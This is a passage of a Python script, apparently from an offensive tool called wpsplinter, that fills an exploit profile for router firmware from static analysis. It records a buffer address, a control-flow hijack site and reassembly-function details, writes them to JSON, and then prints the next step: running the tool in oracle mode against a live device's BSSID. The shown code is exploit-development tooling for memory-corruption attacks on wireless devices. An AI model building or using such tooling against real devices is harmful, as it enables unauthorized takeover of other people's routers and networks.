                      + ", ".join(f"[{p['off']}]{p['value']}" for p in pres))
            # auto-fill the exploit block from static analysis - only when
            # the layout is verified AND the hijack site was found; anything
            # less would fabricate an unusable (or harmful) profile
            complete = (sa.get("layout_verified")
                        and sa.get("reassembly_fn")
                        and sa.get("hijack_jalr"))
            if complete and profile["exploit"]["buffer_addr"] is None:
                profile["exploit"]["buffer_addr"] = sa["buffer_addr"]
                profile["exploit"]["status"] = "static-verified"
                profile["exploit"]["frag2_preserve"] = sa.get("frag2_preserve", [])
                profile["exploit"]["sta_base"] = sa["sta_base"]
                profile["exploit"]["reassembly_fn"] = sa.get("reassembly_fn")
                profile["exploit"]["hijack_lw_site"] = sa.get("hijack_lw_site")
                profile["exploit"]["hijack_jalr"] = sa.get("hijack_jalr")
                profile["exploit"]["binary"] = os.path.relpath(
                    b, rootdir)
                profile["exploit"]["binary_path"] = b
            elif profile["exploit"]["buffer_addr"] is None:
                profile["exploit"]["status"] = (
                    "layout-mismatch" if sa.get("sta_base")
                    else "unverified")
                if not complete:
                    print("    [!] incomplete static analysis - exploit "
                          "block left unverified (status: "
                          f"{profile['exploit']['status']})")

    out = args.output or os.path.join(
        os.path.dirname(os.path.abspath(__file__)),
        "profiles", os.path.basename(fw) + ".json")
    os.makedirs(os.path.dirname(out), exist_ok=True)
    with open(out, "w") as f:
        json.dump(profile, f, indent=2)
    print(f"\n[+] Profile written: {out}")
    print("[i] Next: verify buffer_addr against the live device with the oracle:")
    print("    wpsplinter.py --profile <profile.json> --mode oracle -i <mon> -b <bssid>")


def info_arch(elf):
    return f"{ {EM_MIPS: 'mips'}.get(elf.e_machine, elf.e_machine) }-{'le' if elf.little else 'be'}{32 if not elf.is64 else 64}"


if __name__ == "__main__":
    main()
